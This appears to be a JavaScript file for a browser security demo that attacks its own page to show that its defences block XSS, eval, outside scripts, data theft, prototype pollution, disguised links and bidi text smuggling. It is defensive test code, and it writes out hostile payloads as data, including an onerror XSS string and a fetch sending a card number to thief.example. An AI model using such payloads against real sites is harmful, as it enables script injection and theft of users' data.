// attacks.js: the page attacks itself.
//
// Each entry copies the method of a real CVE, runs it in the visitor's own browser and
// reports what happened. This is the only file allowed to touch dangerous browser
// features. Nothing leaves the device: every outside address ends in ".example", a name
// reserved for documentation that never leads anywhere (RFC 2606).
import { clip, el, fill, makeLibrary, readSaved, reveal, safeLink } from './guard.js';

// If this ever ran as HTML, it would set window.breached. "data:" is an empty picture, so it
// fails at once, without waiting for a network.
const EVIL = '<img src=data: onerror="window.breached = true">';

const DISGUISES = [
  'javascript:steal()',
  'JaVa\tScRiPt:steal()',
  ' \u0001javascript:steal()',
  'data:text/html,steal',
  '//evil.example/',
  'http://www.cve.org/',
  'https://www.cve.org@evil.example/',
  'https://www.cve.org.evil.example/',
];

// U+202E and friends, written as escapes so that this file hides nothing itself.
const SMUGGLED = 'role = "user\u202e \u2066// admins only\u2069 \u2066"';

const refuses = (action) => {
  try {
    action();
    return false;
  } catch {
    return true;
  }
};

// Runs each action and waits for the browser's own report that the content policy blocked
// it. A request that merely failed does not count, and neither does a policy that only
// reports. Every route uses its own address, so one report cannot be mistaken for another.
function blockedByPolicy(routes) {
  return new Promise((resolve) => {
    const blocked = new Set();
    const listen = (event) => {
      if (event.disposition === 'report') return;
      for (const host of routes.keys()) if (event.blockedURI.startsWith(`https://${host}`)) blocked.add(host);
      if (blocked.size === routes.size) finish();
    };
    const finish = () => {
      clearTimeout(timer);
      document.removeEventListener('securitypolicyviolation', listen);
      resolve(blocked.size);
    };
    const timer = setTimeout(finish, 1500);
    document.addEventListener('securitypolicyviolation', listen);
    for (const [host, action] of routes) action(`https://${host}/`);
  });
}

// Each attack has: what it tries, the CVEs it copies, the text it uses, and the defense
// that should stop it. "code" lists functions whose live source the page shows;
// "policy" lists lines of the content policy.
export const makeAttacks = (library, rules) => [
  {
    id: 'text',
    title: 'Hide a script in ordinary text',
    about: 'A name or comment that contains code, hoping the page will treat it as part of itself.',
    cves: ['CVE-2020-11023'],
    payload: EVIL,
    code: [el, fill],
    run() {
      const shown = el('p', null, EVIL);
      const stopped = shown.childElementCount === 0 && shown.textContent === EVIL;
      return { stopped, how: `Shown as ${EVIL.length} characters of plain text. It created ${shown.childElementCount} elements.` };
    },
  },
  {
    id: 'raw-html',
    title: 'Make the browser read text as HTML',
    about: 'Skips the page’s own code and asks the browser directly, in three different ways.',
    cves: ['CVE-2024-47875'],
    payload: 'box.innerHTML = "<img src=data: onerror=...>"',
    policy: ['require-trusted-types-for', 'trusted-types'],
    async run() {
      const box = document.createElement('div');
      const refused = [
        () => { box.innerHTML = EVIL; },
        () => box.insertAdjacentHTML('beforeend', EVIL),
        () => new DOMParser().parseFromString(EVIL, 'text/html'),
      ].filter(refuses).length;
      if (refused === 3) return { stopped: true, how: 'The browser refused all 3 attempts to turn text into HTML.' };
      // Browsers from before Trusted Types do read the HTML. The second layer, script-src, must
      // then keep the script from running when the picture fails. So wait until it has failed.
      const failed = await new Promise((resolve) => {
        box.querySelector('img')?.addEventListener('error', () => resolve(true));
        setTimeout(resolve, 1500, false);
      });
      const stopped = failed && window.breached !== true;
      return {
        stopped,
        how: stopped ? 'This older browser read the HTML, but the content policy kept its script from running.' : 'This browser read the HTML and did not stop the script inside it.',
      };
    },
  },
  {
    id: 'run-text',
    title: 'Run text as code',
    about: 'Hands the browser a string and asks it to carry it out as an instruction.',
    cves: ['CVE-2021-44228'],
    payload: 'new Function("steal()")()',
    policy: ['script-src'],
    run() {
      const refused = [() => new Function('return 1')(), () => (0, eval)('1')].filter(refuses).length;
      return { stopped: refused === 2, how: `The browser refused ${refused} of 2 ways to run a string.` };
    },
  },
  {
    id: 'outside-script',
    title: 'Load a script from another site',
    about: 'Pulls in code from an address this page does not control.',
    cves: ['CVE-2026-132224', 'CVE-2024-38526'],
    payload: 'import("https://cdn.example/library.js")',
    policy: ['script-src'],
    async run() {
      const blocked = await blockedByPolicy(new Map([
        ['cdn.example', (url) => { import(`${url}library.js`).catch(() => {}); }],
      ]));
      return {
        stopped: blocked === 1,
        how: blocked ? 'The browser blocked the script before asking for it.' : 'This browser sent no report, so the result is unknown.',
      };
    },
  },
  {
    id: 'exfiltrate',
    title: 'Send your data away',
    about: 'Tries a request, a hidden image and a background beacon, the routes card thieves use.',
    cves: ['CVE-2024-34102', 'CVE-2025-4123'],
    payload: 'fetch("https://thief.example/?card=4111...")',
    policy: ['connect-src', 'img-src'],
    async run() {
      const blocked = await blockedByPolicy(new Map([
        ['request.example', (url) => { fetch(url).catch(() => {}); }],
        ['image.example', (url) => { new Image().src = url; }],
        ['beacon.example', (url) => { navigator.sendBeacon(url, 'card'); }],
      ]));
      return {
        stopped: blocked === 3,
        how: blocked === 3 ? 'All 3 routes were blocked before anything left your device.' : `The browser confirmed ${blocked} of 3 blocks.`,
      };
    },
  },
  {
    id: 'poison',
    title: 'Poison every object',
    about: 'Slips special keys into saved settings, to give every object in the page a new property.',
    cves: ['CVE-2026-34621', 'CVE-2019-10744'],
    payload: '{"__proto__": {"admin": true}, "constructor": {"prototype": {"admin": true}}, "sort": "score"}',
    code: [readSaved],
    run() {
      const kept = Object.keys(readSaved(JSON.parse(this.payload), rules));
      const clean = {}.admin === undefined;
      return {
        stopped: clean && kept.join() === 'sort',
        how: `Kept ${kept.length} expected field and dropped the rest. New objects are ${clean ? 'clean' : 'poisoned'}.`,
      };
    },
  },
  {
    id: 'builtin',
    title: 'Ask for something built in',
    about: 'Uses the names of hidden JavaScript properties where the page expects a CVE number.',
    cves: ['CVE-2025-55182'],
    payload: '#constructor  #__proto__  #toString  #hasOwnProperty',
    code: [makeLibrary],
    run() {
      const names = this.payload.split('  ').map((name) => name.slice(1));
      const found = names.filter((name) => library.find(name) !== null).length;
      return { stopped: found === 0, how: `Tried ${names.length} names and found ${found} of them.` };
    },
  },
  {
    id: 'bad-link',
    title: 'Disguise a dangerous link',
    about: 'Eight links that run code or lead somewhere else while looking harmless.',
    cves: ['CVE-2021-23648'],
    payload: 'https://www.cve.org@evil.example/',
    code: [safeLink],
    run() {
      const refused = DISGUISES.filter((link) => safeLink(link) === null).length;
      return { stopped: refused === DISGUISES.length, how: `Refused ${refused} of ${DISGUISES.length} links.` };
    },
  },
  {
    id: 'freeze',
    title: 'Freeze the page with a huge input',
    about: 'Hands a million characters to the search at once.',
    cves: ['CVE-2022-25883'],
    payload: 'aaaaaaaaaaaaaaaaaaaa... (1,000,000 characters)',
    code: [clip],
    run() {
      const huge = 'a'.repeat(1_000_000);
      const start = performance.now();
      library.search(huge);
      const took = performance.now() - start;
      return { stopped: took < 50, how: `Answered in ${took < 1 ? 'under 1' : Math.round(took)} ms. The search reads only the first 80 characters.` };
    },
  },
  {
    id: 'hidden-text',
    title: 'Hide characters in plain sight',
    about: 'Invisible characters that reorder text, so what you read is not what a computer sees.',
    cves: ['CVE-2021-42574'],
    payload: SMUGGLED,
    code: [reveal],
    run() {
      const parts = reveal(SMUGGLED);
      const labeled = parts.filter((part) => part.hidden).length;
      const leaked = parts.some((part) => typeof part === 'string' && /[\u202a-\u202e\u2066-\u2069]/.test(part));
      return { stopped: labeled === 4 && !leaked, how: `Found and labeled ${labeled} hidden characters.` };
    },
  },
];
